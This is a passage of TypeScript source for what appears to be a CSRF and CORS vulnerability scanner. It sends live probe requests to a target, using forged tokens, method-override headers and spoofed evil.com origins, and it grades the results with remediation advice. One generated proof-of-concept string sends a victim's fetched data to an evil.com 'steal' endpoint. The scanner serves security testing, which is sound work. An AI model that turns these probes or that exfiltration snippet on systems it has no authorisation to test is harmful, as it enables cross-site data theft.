  } catch (error) {
    return {
      testName,
      category,
      passed: false,
      vulnerable: true,
      details: `Error during expiration test: ${(error as Error).message}`,
      riskLevel: "MEDIUM",
      recommendation: "Manually verify token expiration behavior",
    };
  }
}

/**
 * Test token predictability - REAL analysis
 */
function testTokenPredictability(form: ParsedForm): CSRFTestResult {
  const testName = "Token Predictability Test";
  const category: "Token Validation" = "Token Validation";

  if (!form.tokenValue) {
    return {
      testName,
      category,
      passed: false,
      vulnerable: true,
      details: "No token available for predictability analysis",
      riskLevel: "HIGH",
      recommendation: "Generate unpredictable tokens using cryptographically secure RNG",
    };
  }

  const strength = analyzeTokenStrength(form.tokenValue);
  const predictable = strength.entropyScore < 64 || strength.length < 16;

  return {
    testName,
    category,
    passed: !predictable,
    vulnerable: predictable,
    details: `Predictability analysis: entropy=${strength.entropyScore}bits, length=${strength.length}`,
    evidence: predictable ? `${strength.overallStrength.toUpperCase()} token` : "Strong token",
    riskLevel: assessRisk(predictable, "HIGH"),
    recommendation: predictable
      ? "Use cryptographic random number generator with at least 128 bits of entropy"
      : "Token appears sufficiently unpredictable",
  };
}

// ============================================================================
// REAL CSRF Bypass Tests with Full HTTP Evidence
// ============================================================================

/**
 * Run CSRF bypass tests against a target - ALL TESTS MAKE REAL REQUESTS
 */
async function runBypassTests(url: string, form: ParsedForm): Promise<BypassTestResult[]> {
  const results: BypassTestResult[] = [];

  // Only run bypass tests on state-changing forms
  if (!STATE_CHANGING_METHODS.includes(form.method)) {
    results.push({
      technique: "Skipped",
      description: "Form uses GET method, CSRF bypass tests not applicable",
      successful: false,
      riskLevel: "INFO",
      details: "GET requests are not typically protected by CSRF tokens",
    });
    return results;
  }

  // Run all bypass tests
  results.push(await testMethodOverrideBypass(url, form));
  results.push(await testHeaderMethodOverride(url, form));
  results.push(await testJSONContentTypeBypass(url, form));
  results.push(await testTokenOmission(url, form));
  results.push(await testEmptyToken(url, form));
  results.push(await testUserSuppliedToken(url, form));
  results.push(await testReferrerManipulation(url, form));

  return results;
}

/**
 * Test method override via GET parameter - REAL HTTP request
 */
async function testMethodOverrideBypass(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "Method Override (GET Parameter)";
  const description = "Testing if _method=POST parameter can override HTTP method";

  try {
    const params = new URLSearchParams();
    form.fields.forEach(field => {
      if (field.type !== "hidden" || field.name !== form.tokenName) {
        params.append(field.name, field.value || "test");
      }
    });
    params.append("_method", form.method);

    const testUrl = `${form.action}?${params.toString()}`;
    const requestHeaders: Record<string, string> = {
      "X-HTTP-Method-Override": form.method,
      "Accept": "application/json, text/html",
    };

    const response = await makeRequest(testUrl, {
      method: "GET",
      headers: requestHeaders,
    });

    const possiblySuccessful = [200, 201, 202, 301, 302, 303, 307, 308].includes(response.status) &&
      response.status !== 403 && response.status !== 405;

    return {
      technique,
      description,
      successful: possiblySuccessful,
      statusCode: response.status,
      responseTime: response.time,
      responseBodySnippet: truncate(response.body, 150),
      riskLevel: assessRisk(possiblySuccessful, "HIGH"),
      details: `Response: ${response.status}. Method override via GET parameter ${
        possiblySuccessful ? "may be accepted" : "appears blocked"
      }`,
      pocRequest: {
        method: "GET",
        url: testUrl,
        headers: requestHeaders,
      },
    };
  } catch (error) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "MEDIUM",
      details: `Test failed: ${(error as Error).message}`,
    };
  }
}

/**
 * Test header-based method override - REAL HTTP request
 */
async function testHeaderMethodOverride(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "Header Method Override";
  const description = "Testing X-HTTP-Method-Override and similar headers";

  const headersToTest = [
    "X-HTTP-Method-Override",
    "X-Method-Override",
    "X-HTTP-Method",
    "X-Method",
  ];

  const results: { header: string; status: number; accepted: boolean }[] = [];

  for (const header of headersToTest) {
    try {
      const formData = new URLSearchParams();
      form.fields.forEach(field => {
        if (field.type !== "hidden" || field.name !== form.tokenName) {
          formData.append(field.name, field.value || "test");
        }
      });

      const response = await makeRequest(form.action, {
        method: "POST",
        headers: {
          [header]: form.method,
          "Content-Type": "application/x-www-form-urlencoded",
          "Accept": "*/*",
        },
        body: formData.toString(),
      });

      const accepted = [200, 201, 202, 301, 302].includes(response.status) &&
        response.status !== 403 && response.status !== 405;
      
      results.push({ header, status: response.status, accepted });
    } catch {
      // Continue testing other headers
    }
  }

  const anySuccess = results.some(r => r.accepted);

  return {
    technique,
    description,
    successful: anySuccess,
    riskLevel: assessRisk(anySuccess, "HIGH"),
    details: results.map(r => `${r.header}: ${r.status} (${r.accepted ? "ACCEPTED" : "blocked"})`).join("; "),
    recommendation: anySuccess
      ? "Block method override headers or validate them strictly"
      : "Method override headers appear properly handled",
  };
}

/**
 * Test JSON Content-Type bypass - REAL HTTP request
 * Some frameworks skip CSRF validation for JSON!
 */
async function testJSONContentTypeBypass(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "JSON Content-Type Bypass";
  const description = "Some frameworks skip CSRF validation for JSON requests";

  try {
    const jsonPayload: Record<string, string> = {};
    form.fields.forEach(field => {
      if (field.type !== "hidden" || field.name !== form.tokenName) {
        jsonPayload[field.name] = field.value || "test_value";
      }
    });

    const requestHeaders: Record<string, string> = {
      "Content-Type": "application/json",
      "Accept": "application/json",
      "X-Requested-With": "XMLHttpRequest",
    };

    const response = await makeRequest(form.action, {
      method: form.method,
      headers: requestHeaders,
      body: JSON.stringify(jsonPayload),
    });

    const possiblyAccepted = [200, 201, 202, 204, 301, 302].includes(response.status) &&
      response.status !== 403 && response.status !== 400;

    return {
      technique,
      description,
      successful: possiblyAccepted,
      statusCode: response.status,
      responseTime: response.time,
      responseBodySnippet: truncate(response.body, 150),
      riskLevel: assessRisk(possiblyAccepted, "CRITICAL"),
      details: `JSON request returned ${response.status}. ${
        possiblyAccepted
          ? "Server may accept JSON without CSRF token!"
          : "JSON requests appear to require valid CSRF token"
      }`,
      pocRequest: {
        method: form.method,
        url: form.action,
        headers: requestHeaders,
        body: JSON.stringify(jsonPayload),
      },
      recommendation: possiblyAccepted
        ? "CRITICAL: Ensure CSRF validation applies to all content types including JSON"
        : "Good: CSRF validation appears to apply to JSON requests",
    };
  } catch (error) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "MEDIUM",
      details: `Test failed: ${(error as Error).message}`,
    };
  }
}

/**
 * Test if request succeeds without CSRF token - REAL HTTP request
 */
async function testTokenOmission(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "Token Omission";
  const description = "Testing if request succeeds when CSRF token is completely omitted";

  try {
    const formData = new URLSearchParams();
    form.fields.forEach(field => {
      if (field.name !== form.tokenName) {
        formData.append(field.name, field.value || "test_value");
      }
    });

    const requestHeaders: Record<string, string> = {
      "Content-Type": "application/x-www-form-urlencoded",
      "Accept": "*/*",
    };

    const response = await makeRequest(form.action, {
      method: form.method,
      headers: requestHeaders,
      body: formData.toString(),
    });

    const possiblyAccepted = [200, 201, 202, 301, 302, 303, 307].includes(response.status) &&
      response.status !== 403 && response.status !== 401;

    return {
      technique,
      description,
      successful: possiblyAccepted,
      statusCode: response.status,
      responseTime: response.time,
      responseBodySnippet: truncate(response.body, 150),
      riskLevel: assessRisk(possiblyAccepted, "CRITICAL"),
      details: `Request without token returned ${response.status}. ${
        possiblyAccepted
          ? "Request accepted without CSRF token!"
          : "Server correctly rejected request without token"
      }`,
      pocRequest: {
        method: form.method,
        url: form.action,
        headers: requestHeaders,
        body: formData.toString(),
      },
      recommendation: possiblyAccepted
        ? "CRITICAL: Server must reject requests without valid CSRF token"
        : "Good: Token omission is properly handled",
    };
  } catch (error) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "MEDIUM",
      details: `Test failed: ${(error as Error).message}`,
    };
  }
}

/**
 * Test if empty string token is accepted - REAL HTTP request
 */
async function testEmptyToken(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "Empty Token";
  const description = "Testing if empty string is accepted as CSRF token";

  if (!form.tokenName) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "INFO",
      details: "No token name found, cannot test empty token",
    };
  }

  try {
    const formData = new URLSearchParams();
    form.fields.forEach(field => {
      if (field.name === form.tokenName) {
        formData.append(field.name, "");
      } else {
        formData.append(field.name, field.value || "test_value");
      }
    });

    const response = await makeRequest(form.action, {
      method: form.method,
      headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "*/*",
      },
      body: formData.toString(),
    });

    const possiblyAccepted = [200, 201, 202, 301, 302].includes(response.status) &&
      response.status !== 403;

    return {
      technique,
      description,
      successful: possiblyAccepted,
      statusCode: response.status,
      responseTime: response.time,
      responseBodySnippet: truncate(response.body, 150),
      riskLevel: assessRisk(possiblyAccepted, "HIGH"),
      details: `Empty token returned ${response.status}. ${
        possiblyAccepted ? "Empty token was accepted!" : "Empty token was rejected"
      }`,
      recommendation: possiblyAccepted
        ? "Validate that CSRF token is non-empty"
        : "Good: Empty tokens are rejected",
    };
  } catch (error) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "MEDIUM",
      details: `Test failed: ${(error as Error).message}`,
    };
  }
}

/**
 * Test if user-supplied token is accepted - REAL HTTP request
 */
async function testUserSuppliedToken(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "User-Supplied Token";
  const description = "Testing if attacker-controlled token value is accepted";

  if (!form.tokenName) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "INFO",
      details: "No token name found, cannot test user-supplied token",
    };
  }

  try {
    const fakeTokens = [
      "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
      "12345678901234567890123456789012",
      "attacker-controlled-token-value",
      "csrf-token-forged-by-attacker",
    ];

    let anyAccepted = false;
    let lastStatus = 0;
    let lastBody = "";

    for (const fakeToken of fakeTokens) {
      const formData = new URLSearchParams();
      form.fields.forEach(field => {
        if (field.name === form.tokenName) {
          formData.append(field.name, fakeToken);
        } else {
          formData.append(field.name, field.value || "test_value");
        }
      });

      const response = await makeRequest(form.action, {
        method: form.method,
        headers: {
          "Content-Type": "application/x-www-form-urlencoded",
          "Accept": "*/*",
        },
        body: formData.toString(),
      });

      lastStatus = response.status;
      lastBody = response.body;

      if ([200, 201, 202, 301, 302].includes(response.status) && response.status !== 403) {
        anyAccepted = true;
        break;
      }
    }

    return {
      technique,
      description,
      successful: anyAccepted,
      statusCode: lastStatus,
      responseTime: 0,
      responseBodySnippet: truncate(lastBody, 150),
      riskLevel: assessRisk(anyAccepted, "CRITICAL"),
      details: `User-supplied tokens ${anyAccepted ? "were ACCEPTED!" : "were rejected"} (status: ${lastStatus})`,
      recommendation: anyAccepted
        ? "CRITICAL: Validate CSRF tokens server-side, reject arbitrary values"
        : "Good: User-supplied tokens are properly validated",
    };
  } catch (error) {
    return {
      technique,
      description,
      successful: false,
      riskLevel: "MEDIUM",
      details: `Test failed: ${(error as Error).message}`,
    };
  }
}

/**
 * Test Referrer/Origin header manipulation - REAL HTTP request
 */
async function testReferrerManipulation(url: string, form: ParsedForm): Promise<BypassTestResult> {
  const technique = "Referrer/Origin Manipulation";
  const description = "Testing various referrer/origin header scenarios";

  const referrerTests = [
    { name: "Missing Referrer", headers: {} as Record<string, string> },
    { name: "Empty Referrer", headers: { Referer: "" } },
    { name: "Null Origin", headers: { Origin: "null" } },
    { name: "Different Domain", headers: { Referer: "https://evil.com/", Origin: "https://evil.com" } },
    { name: "Subdomain Origin", headers: { Origin: `https://evil.${extractDomain(url)}` } },
  ];

  const results: { test: string; status: number; accepted: boolean }[] = [];

  for (const test of referrerTests) {
    try {
      const formData = new URLSearchParams();
      form.fields.forEach(field => {
        formData.append(field.name, field.value || "test_value");
      });

      const response = await makeRequest(form.action, {
        method: form.method,
        headers: {
          "Content-Type": "application/x-www-form-urlencoded",
          "Accept": "*/*",
          ...test.headers,
        },
        body: formData.toString(),
      });

      const accepted = [200, 201, 202, 301, 302].includes(response.status) &&
        response.status !== 403 && response.status !== 401;

      results.push({
        test: test.name,
        status: response.status,
        accepted,
      });
    } catch {
      // Skip failed tests
    }
  }

  const vulnerableScenarios = results.filter(r => r.accepted);

  return {
    technique,
    description,
    successful: vulnerableScenarios.length > 0,
    riskLevel: assessRisk(vulnerableScenarios.length > 0, "HIGH"),
    details: results.map(r => `${r.test}: ${r.status} (${r.accepted ? "ACCEPTED" : "rejected"})`).join("; "),
    recommendation: vulnerableScenarios.length > 0
      ? `Vulnerable scenarios: ${vulnerableScenarios.map(r => r.test).join(", ")}. Implement strict origin validation.`
      : "Good: Referrer/Origin validation appears effective",
  };
}

// ============================================================================
// REAL CORS Misconfiguration Detection
// ============================================================================

/**
 * Detect CORS misconfigurations - ALL TESTS MAKE REAL REQUESTS
 */
async function detectCORSMisconfigurations(url: string): Promise<CORSResult[]> {
  const results: CORSResult[] = [];

  results.push(await testWildcardOriginWithCredentials(url));
  results.push(await testOriginReflection(url));
  results.push(await testNullOriginAcceptance(url));
  results.push(await testSubdomainTrust(url));
  results.push(await testPreflightCache(url));
  results.push(await testExposedHeaders(url));

  return results;
}

/**
 * Test wildcard origin with credentials - REAL HTTP request
 */
async function testWildcardOriginWithCredentials(url: string): Promise<CORSResult> {
  const checkName = "Wildcard Origin + Credentials";
  const description = "Checking if Access-Control-Allow-Origin: * is combined with credentials";

  try {
    const response = await makeRequest(url, {
      method: "OPTIONS",
      headers: {
        "Origin": "https://evil.com",
        "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": "Content-Type",
      },
    });

    const acao = response.headers.get("access-control-allow-origin");
    const acac = response.headers.get("access-control-allow-credentials");

    const isWildcard = acao === "*";
    const allowsCredentials = acac === "true";

    const vulnerable = isWildcard && allowsCredentials;

    return {
      checkName,
      description,
      vulnerable,
      details: `Allow-Origin: ${acao || "not set"}, Allow-Credentials: ${acac || "not set"}`,
      headers: {
        "Access-Control-Allow-Origin": acao || "(absent)",
        "Access-Control-Allow-Credentials": acac || "(absent)",
      },
      riskLevel: assessRisk(vulnerable, "CRITICAL"),
      recommendation: vulnerable
        ? "CRITICAL: Never use wildcard origin with credentials enabled"
        : "Good: No dangerous wildcard+credentials combination",
      pocExploit: vulnerable ? `// CORS Exploit - Wildcard + Credentials
fetch("${url}", {
  credentials: "include",
  headers: { "Origin": "https://evil.com" }
}).then(r => r.text()).then(data => {
  // Send stolen data to attacker
  fetch("https://evil.com/steal?data=" + btoa(data));
});` : undefined,
    };
  } catch (error) {
    return {
      checkName,
      description,
      vulnerable: false,
      details: `Test failed: ${(error as Error).message}`,
      riskLevel: "MEDIUM",
      recommendation: "Unable to determine CORS configuration",
    };
  }
}

/**
 * Test if origin header is reflected back - REAL HTTP request
 */
async function testOriginReflection(url: string): Promise<CORSResult> {
  const checkName = "Origin Reflection";
  const description = "Checking if arbitrary Origin header is reflected in ACAO";

  const testOrigins = [
    `https://evil-${Date.now()}.com`,
    `https://attacker.example.com`,
  ];

  const reflectedOrigins: string[] = [];

  for (const origin of testOrigins) {
    try {
      const response = await makeRequest(url, {
        method: "OPTIONS",
        headers: {
          "Origin": origin,
          "Access-Control-Request-Method": "GET",
        },
      });

      const acao = response.headers.get("access-control-allow-origin");
      if (acao && acao === origin) {
        reflectedOrigins.push(`${origin} -> ${acao}`);
      }
    } catch {
      // Continue testing
    }
  }

  const vulnerable = reflectedOrigins.length > 0;

  return {
    checkName,
    description,
    vulnerable,
    details: vulnerable
      ? `Arbitrary origins reflected: ${reflectedOrigins.join(", ")}`
      : "Origin reflection not detected",
    riskLevel: assessRisk(vulnerable, "HIGH"),
    recommendation: vulnerable
      ? "Use whitelist approach for allowed origins instead of reflection"
      : "Good: Origin header is not arbitrarily reflected",
    pocExploit: vulnerable ? `// Origin Reflection Exploit
const stolenData = await fetch("${url}", {
  headers: { "Origin": "https://your-domain.com" }
});
// If reflected, can bypass SOP restrictions` : undefined,
  };
}

/**
 * Test null origin acceptance - REAL HTTP request
 */
async function testNullOriginAcceptance(url: string): Promise<CORSResult> {
  const checkName = "Null Origin Acceptance";
  const description = "Checking if 'null' origin is accepted (file:// exploit vector)";

  try {
    const response = await makeRequest(url, {
      method: "OPTIONS",
      headers: {
        "Origin": "null",
        "Access-Control-Request-Method": "GET",
      },
    });

    const acao = response.headers.get("access-control-allow-origin");
    const acceptsNull = acao === "null";

    return {
      checkName,
      description,
      vulnerable: acceptsNull,
      details: `Response to null origin: Allow-Origin = ${acao || "(not set)"}`,
      headers: {
        "Access-Control-Allow-Origin": acao || "(absent)",
      },
      riskLevel: assessRisk(acceptsNull, "MEDIUM"),
      recommendation: acceptsNull
        ? "Consider rejecting null origin to prevent file:// based attacks"
        : "Good: Null origin is not explicitly accepted",
    };
  } catch (error) {
    return {
      checkName,
      description,
      vulnerable: false,
      details: `Test failed: ${(error as Error).message}`,
      riskLevel: "LOW",
      recommendation: "Unable to test null origin acceptance",
    };
  }
}

/**
 * Test subdomain trust issues - REAL HTTP request
 */
async function testSubdomainTrust(url: string): Promise<CORSResult> {
  const checkName = "Subdomain Trust Issues";
  const description = "Checking if subdomains are trusted for cross-origin requests";

  const domain = extractDomain(url);
  if (!domain) {
    return {
      checkName,
      description,
      vulnerable: false,
      details: "Could not extract domain from URL",
      riskLevel: "INFO",
      recommendation: "Manual review required",
    };
  }

  const subdomainOrigins = [
    `https://${domain}`,
    `https://www.${domain}`,
    `https://app.${domain}`,
    `https://static.${domain}`,
    `https://evil.${domain}`,
  ];

  const trustedSubdomains: string[] = [];

  for (const origin of subdomainOrigins) {
    try {
      const response = await makeRequest(url, {
        method: "OPTIONS",
        headers: {
          "Origin": origin,
          "Access-Control-Request-Method": "GET",
        },
      });

      const acao = response.headers.get("access-control-allow-origin");
      if (acao && (acao === origin || acao === `https://${domain}` || acao === "*" )) {
        trustedSubdomains.push(origin);
      }
    } catch {
      // Continue testing
    }
  }

  const evilTrusted = trustedSubdomains.includes(`https://evil.${domain}`);

  return {
    checkName,
    description,
    vulnerable: evilTrusted,
    details: `Trusted origins: ${trustedSubdomains.join(", ") || "none detected"}`,
    riskLevel: assessRisk(evilTrusted, "HIGH"),
    recommendation: evilTrusted
      ? "Restrict which subdomains are trusted - avoid wildcards"
      : "Good: Subdomain trust appears restricted",
  };
}

/**
 * Test preflight cache manipulation potential - REAL HTTP request
 */
async function testPreflightCache(url: string): Promise<CORSResult> {
  const checkName = "Preflight Cache Configuration";
  const description = "Checking preflight cache settings for potential manipulation";

  try {
    const response = await makeRequest(url, {
      method: "OPTIONS",
      headers: {
        "Origin": "https://example.com",
        "Access-Control-Request-Method": "POST",
        "Access-Control-Request-Headers": "Content-Type",
      },
    });

    const maxAge = response.headers.get("access-control-max-age");
    const ageValue = maxAge ? parseInt(maxAge, 10) : 0;

    const longCache = ageValue > 3600; // More than 1 hour

    return {
      checkName,
      description,
      vulnerable: longCache,
      details: `Max-Age: ${maxAge || "(not set)"} seconds (${ageValue > 0 ? `${(ageValue / 60).toFixed(1)} minutes` : "no caching"})`,
      headers: {
        "Access-Control-Max-Age": maxAge || "(absent)",
      },
      riskLevel: assessRisk(longCache, "MEDIUM"),
      recommendation: longCache
        ? "Consider reducing preflight cache duration to limit attack window"
        : "Good: Preflight cache duration is reasonable",
    };
  } catch (error) {
    return {
      checkName,
      description,
      vulnerable: false,
      details: `Test failed: ${(error as Error).message}`,
      riskLevel: "LOW",
      recommendation: "Unable to determine preflight cache settings",
    };
  }
}

/**
 * Test exposed sensitive headers via CORS - REAL HTTP request
 */
async function testExposedHeaders(url: string): Promise<CORSResult> {
  const checkName = "Exposed Headers Analysis";
  const description = "Checking if sensitive headers are exposed via Access-Control-Expose-Headers";

  const sensitiveHeaderPatterns = [
    /authorization/i,
    /cookie/i,
    /set-cookie/i,
    /x-auth/i,
    /x-csrf/i,
    /x-xsrf/i,
    /www-authenticate/i,
    /proxy-authenticate/i,
  ];

  try {
    const response = await makeRequest(url, {
      method: "GET",
      headers: {
        "Origin": "https://example.com",
      },
    });

    const exposedHeaders = response.headers.get("access-control-expose-headers") || "";
    const exposedList = exposedHeaders.split(",").map(h => h.trim()).filter(Boolean);

    const sensitiveExposed = exposedList.filter(header =>
      sensitiveHeaderPatterns.some(pattern => pattern.test(header))
    );

    const vulnerable = sensitiveExposed.length > 0;

    return {
      checkName,
      description,
      vulnerable,
      details: `Exposed headers: ${exposedList.join(", ") || "(none)"}${
        sensitiveExposed.length > 0 ? `. Sensitive: ${sensitiveExposed.join(", ")}` : ""
      }`,
      headers: {
        "Access-Control-Expose-Headers": exposedHeaders || "(absent)",
      },
      riskLevel: assessRisk(vulnerable, "MEDIUM"),
      recommendation: vulnerable
        ? `Avoid exposing sensitive headers: ${sensitiveExposed.join(", ")}`
        : "Good: No sensitive headers exposed via CORS",
    };
  } catch (error) {
    return {
      checkName,
      description,
      vulnerable: false,
      details: `Test failed: ${(error as Error).message}`,
      riskLevel: "LOW",
      recommendation: "Unable to analyze exposed headers",
    };
  }
}

// ============================================================================
// Main Scan Function - REAL Comprehensive Analysis
// ============================================================================

/**
 * Perform comprehensive CSRF scan on target URL - PRODUCTION READY
 */
async function performCSRFScan(
  targetUrl: string,
  options: {
    runBypassTests?: boolean;
    runCORSTests?: boolean;
    maxForms?: number;
  } = {}
): Promise<CSRFScanResult> {
  const startTime = Date.now();
  const {
    runBypassTests = true,
    runCORSTests = true,
    maxForms = 10,
  } = options;

  // Normalize URL
  let normalizedUrl = targetUrl;
  if (!normalizedUrl.match(/^https?:\/\//)) {
    normalizedUrl = `http://${normalizedUrl}`;
  }

  // Fetch target page - REAL HTTP request
  const page = await fetchPage(normalizedUrl);

  if (page.status >= 400) {
    throw new Error(`Failed to fetch target URL: HTTP ${page.status}`);
  }

  // Parse forms - REAL HTML parsing
  const forms = parseForms(page.html, normalizedUrl).slice(0, maxForms);

  // Analyze cookies - REAL cookie parsing
  const cookieHeaders = analyzeSetCookieHeaders(page.setCookieHeaders);

  // Determine cookie-based protection
  const hasSameSiteStrict = cookieHeaders.some(c => c.sameSite === 'Strict');
  const hasSameSiteLax = cookieHeaders.some(c => c.sameSite === 'Lax');
  const hasAnySameSite = hasSameSiteStrict || hasSameSiteLax;

  // Find session cookie
  const sessionCookie = cookieHeaders.find(c => c.isSessionCookie);

  // Build form analyses with REAL data
  const formsAnalysis: CSRFFormAnalysis[] = [];
  let highestRisk: RiskLevel = "INFO";
  let totalProtectionScore = 0;

  for (let i = 0; i < forms.length; i++) {
    const form = forms[i];
    
    // Assess CSRF status including cookie analysis
    const csrfStatus = assessCSRFStatus(form, { hasSameSite: hasAnySameSite });
    const tokenStrength = form.tokenValue ? analyzeTokenStrength(form.tokenValue) : undefined;

    // Generate vulnerabilities list
    const vulnerabilities: CSRFFormVulnerability[] = [];

    // Check for missing token on state-changing forms
    if (form.isStateChanging && !form.hasCsrfToken && !hasAnySameSite) {
      vulnerabilities.push({
        type: 'missing-token',
        severity: SENSITIVE_ACTIONS.some(p => p.test(form.action)) ? 'CRITICAL' : 'HIGH',
        description: `State-changing form at ${form.action} lacks CSRF token`,
        proofOfConcept: generateCSRFPOC(form.action, form.method, form.fields),
      });
    }

    // Check for weak token
    if (form.hasCsrfToken && tokenStrength && tokenStrength.score < 50) {
      vulnerabilities.push({
        type: 'weak-validation',
        severity: tokenStrength.score < 25 ? 'HIGH' : 'MEDIUM',
        description: `Weak CSRF token detected: ${tokenStrength.formatIssues.join(', ')}`,
        proofOfConcept: '// Weak token may be predictable\n' + generateJSCSRFPOC(form.action, form.method, form.fields, form.tokenName),
      });
    }

    // Calculate protection score for this form
    let protectionScore = 0;
    if (form.hasCsrfToken) protectionScore += 40;
    if (hasAnySameSite) protectionScore += 30;
    if (tokenStrength && tokenStrength.score >= 70) protectionScore += 20;
    if (form.sameOriginAction) protectionScore += 10;
    if (!form.isStateChanging) protectionScore = Math.max(protectionScore, 80); // Non-state-changing is less risky

    // Build analysis result
    const analysis: CSRFFormAnalysis = {
      form: {
        action: form.action,
        method: form.method,
        hasCSRFToken: form.hasCsrfToken,
        tokenFieldName: form.tokenName,
        tokenValue: form.tokenValue,
        sameOriginAction: form.sameOriginAction,
        isStateChanging: form.isStateChanging,
      },
      cookieAnalysis: {
        hasSameSiteStrict,
        hasSameSiteLax,
        sameSiteValue: hasSameSiteStrict ? 'Strict' : hasSameSiteLax ? 'Lax' : 'Not Set',
        sessionCookieName: sessionCookie?.name,
        sessionCookieSecure: sessionCookie?.secure || false,
        sessionCookieHttpOnly: sessionCookie?.httpOnly || false,
      },
      vulnerabilities,
      protectionScore,
    };

    formsAnalysis.push(analysis);
    totalProtectionScore += protectionScore;

    // Update highest risk
    const riskOrder: Record<RiskLevel, number> = { CRITICAL: 4, HIGH: 3, MEDIUM: 2, LOW: 1, INFO: 0 };
    if (riskOrder[csrfStatus.riskLevel] > riskOrder[highestRisk]) {
      highestRisk = csrfStatus.riskLevel;
    }
    
    // Also check vulnerability severities
    for (const vuln of vulnerabilities) {
      if (riskOrder[vuln.severity] > riskOrder[highestRisk]) {
        highestRisk = vuln.severity;
      }
    }
  }

  // Run token validation tests on first state-changing form
  const targetForm = forms.find(f => STATE_CHANGING_METHODS.includes(f.method)) || forms[0];
  
  const tokenValidation: TokenValidationResult = {
    uniquenessTest: await testTokenUniqueness(normalizedUrl, targetForm),
    formatTest: testTokenFormat(targetForm),
    expirationTest: await testTokenExpiration(normalizedUrl, targetForm),
    predictabilityTest: testTokenPredictability(targetForm),
    bindingTest: {
      testName: "Session Binding Test",
      category: "Token Validation",
      passed: true,
      vulnerable: false,
      details: "Note: Full session binding test requires authentication context",
      riskLevel: "INFO",
      recommendation: "Ensure tokens are bound to user session",
    },
  };

  // Run bypass tests - REAL HTTP requests
  const bypassTests: BypassTestResult[] = [];
  if (runBypassTests && targetForm) {
    const results = await runBypassTests(normalizedUrl, targetForm);
    bypassTests.push(...results);
  }

  // Run CORS tests - REAL HTTP requests
  const corsMisconfigurations: CORSResult[] = [];
  if (runCORSTests) {
    const results = await detectCORSMisconfigurations(normalizedUrl);
    corsMisconfigurations.push(...results);
    
    // Update risk based on CORS findings
    for (const corsResult of corsMisconfigurations) {
      const riskOrder: Record<RiskLevel, number> = { CRITICAL: 4, HIGH: 3, MEDIUM: 2, LOW: 1, INFO: 0 };
      if (corsResult.vulnerable && riskOrder[corsResult.riskLevel] > riskOrder[highestRisk]) {
        highestRisk = corsResult.riskLevel;
      }
    }
  }

  // Calculate overall security score
  const avgProtectionScore = forms.length > 0 ? totalProtectionScore / forms.length : 50;
  const bypassPenalty = bypassTests.filter(b => b.successful).length * 10;
  const corsPenalty = corsMisconfigurations.filter(c => c.vulnerable).length * 5;
  const cookiePenalty = cookieHeaders.filter(c => c.issues.length > 0).length * 3;
  
  let securityScore = Math.round(avgProtectionScore - bypassPenalty - corsPenalty - cookiePenalty);
  securityScore = Math.max(0, Math.min(100, securityScore));

  // Compile summary
  const summary: ScanSummary = {
    totalForms: forms.length,
    protectedForms: formsAnalysis.filter(f => f.form.hasCSRFToken || f.cookieAnalysis.sameSiteValue !== 'Not Set').length,
    unprotectedForms: formsAnalysis.filter(f => !f.form.hasCSRFToken && f.cookieAnalysis.sameSiteValue === 'Not Set' && f.form.isStateChanging).length,
    criticalFindings: [...formsAnalysis.flatMap(f => f.vulnerabilities), ...bypassTests, ...corsMisconfigurations]
      .filter((f: any) => f.riskLevel === 'CRITICAL' || f.severity === 'CRITICAL').length,
    highFindings: [...formsAnalysis.flatMap(f => f.vulnerabilities), ...bypassTests, ...corsMisconfigurations]
      .filter((f: any) => f.riskLevel === 'HIGH' || f.severity === 'HIGH').length,
    mediumFindings: [...formsAnalysis.flatMap(f => f.vulnerabilities), ...bypassTests, ...corsMisconfigurations]
      .filter((f: any) => f.riskLevel === 'MEDIUM' || f.severity === 'MEDIUM').length,
    lowFindings: [...formsAnalysis.flatMap(f => f.vulnerabilities), ...bypassTests, ...corsMisconfigurations]
      .filter((f: any) => f.riskLevel === 'LOW' || f.severity === 'LOW').length,
    bypassesPossible: bypassTests.filter(b => b.successful).length,
    corsIssues: corsMisconfigurations.filter(c => c.vulnerable).length,
    cookieIssues: cookieHeaders.filter(c => c.issues.length > 0).length,
  };

  // Generate actionable recommendations
  const recommendations: string[] = [];
  
  if (summary.unprotectedForms > 0) {
    recommendations.push(`URGENT: ${summary.unprotectedForms} unprotected state-changing form(s) found - implement CSRF protection immediately`);
  }
  
  if (summary.criticalFindings > 0) {
    recommendations.push(`CRITICAL: ${summary.criticalFindings} critical vulnerability(ies) require immediate attention`);
  }
  
  if (bypassTests.some(b => b.successful)) {
    recommendations.push('CRITICAL: CSRF bypass techniques were successful - review server-side validation');
  }
  
  if (!hasAnySameSite) {
    recommendations.push('RECOMMENDED: Add SameSite attribute to session cookies for additional CSRF protection');
  }
  
  if (sessionCookie && !sessionCookie.secure) {
    recommendations.push('HIGH: Session cookie missing Secure flag - enable HTTPS-only transmission');
  }
  
  if (sessionCookie && !sessionCookie.httpOnly) {
    recommendations.push('HIGH: Session cookie missing HttpOnly flag - enables XSS-based session theft');
  }
  
  if (securityScore >= 80) {
    recommendations.push('Overall CSRF posture is GOOD - continue monitoring');
  } else if (securityScore >= 50) {
    recommendations.push('Overall CSRF posture needs IMPROVEMENT - address highlighted issues');
  } else {
    recommendations.push('Overall CSRF posture is POOR - immediate remediation required');
  }

  const scanDuration = Date.now() - startTime;

  return {
    targetUrl: normalizedUrl,
    scanTimestamp: getTimestamp(),
    scanDuration,
    overallRiskLevel: highestRisk,
    securityScore,
    formsAnalysis,
    tokenValidation,
    bypassTests,
    corsMisconfigurations,
    cookieHeaders,
    summary,
    recommendations,
  };
}

// ============================================================================
// API Routes Handler
// ============================================================================

/**
 * Handle API requests
 */
async function handleRequest(request: Request): Promise<Response> {
  const url = new URL(request.url);
  const path = url.pathname;

